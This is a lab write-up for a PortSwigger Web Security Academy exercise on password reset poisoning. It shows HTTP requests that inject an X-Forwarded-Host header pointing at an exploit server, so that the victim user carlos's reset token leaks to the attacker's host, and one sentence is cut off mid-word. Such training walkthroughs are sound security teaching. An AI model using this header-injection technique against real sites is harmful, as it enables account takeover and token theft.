---
title: "Password Reset Poisoning via Middleware | PortSwigger"
description: >-
  Password Reset Poisoning via Middleware notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Password Reset Poisoning via Middleware

### Password Reset Poisoning via Middleware

{% embed URL="https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware" %}

This lab is vulnerable to an attack of **password reset poisoning**. /
The user **carlos** systematically clicks on the links contained in the emails he receives.

Final objective: **access the carlos account**.

* Valid credentials:
* `wiener:peter`
* Emails sent to our account can be accessed via the ** email client of the exploit server**.

<figure><img src="../../.gitbook/assets/{4CE0147A-0D97-4DAB-B34A-7FDDF6143B04}.png" alt=""><figcaption></figcaption></figure>

The password reset feature is accessible and allows to enter a user name.

<figure><img src="../../.gitbook/assets/{ECAF0892-E022-4D7A-95DF-E26517ED2C46}.png" alt=""><figcaption></figcaption></figure>

When you initiate a reset request with our own account (`wiener`), an email is sent containing a link of this type:

{% code overflow="wrap" %}
```bash
https://0a45005104c7f2228168b62400a90036.web-security-academy.net/forgot-password?temp-forgot-password-token=wadsb5f13habt0byz2ifrf68srpga96p
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{8D7779ED-8D23-4812-879E-C97A2942A343}.png" alt=""><figcaption></figcaption></figure>

This link redirects to a page to define a new password using a temporary **token**.

<figure><img src="../../.gitbook/assets/{0586464B-2D04-473F-A6F1-BC69D274F120}.png" alt=""><figcaption></figcaption></figure>

**Manipulation Test via Burp Suite**

By intercepting the password reset request with **Burp Suite**, we add the following HTTP header:

```http
X-Forwarded-Host: test.com

username=wiener
```

The received email still contains the valid token, but **l

<figure><img src="../../.gitbook/assets/{ED3E5A92-52AD-4FED-A12C-6D0F0A04F762}.png" alt=""><figcaption></figcaption></figure>

This indicates that the application ** trusts the `X-Forwarded-Host`** header to generate the reset link.

```http
X-Forwarded-Host: exploit-0af100e80420f2c381b0b5a301a8008c.exploit-server.net

username=carlos
```

**Exploitation on victim**

Repeat the attack, this time targeting **carlos** and using the URL of **exploit server**

An email is sent to carlos containing a reset link **hosted on our exploit server**, with a valid **token**:

```bash
/forgot-password?temp-forgot-password-token=r5jf8u0c48zh54pgoqx8jol619pboi3i
```

<figure><img src="../../.gitbook/assets/{DD9322C2-94F4-4206-B541-2FAF5EEBE2E0}.png" alt=""><figcaption></figcaption></figure>
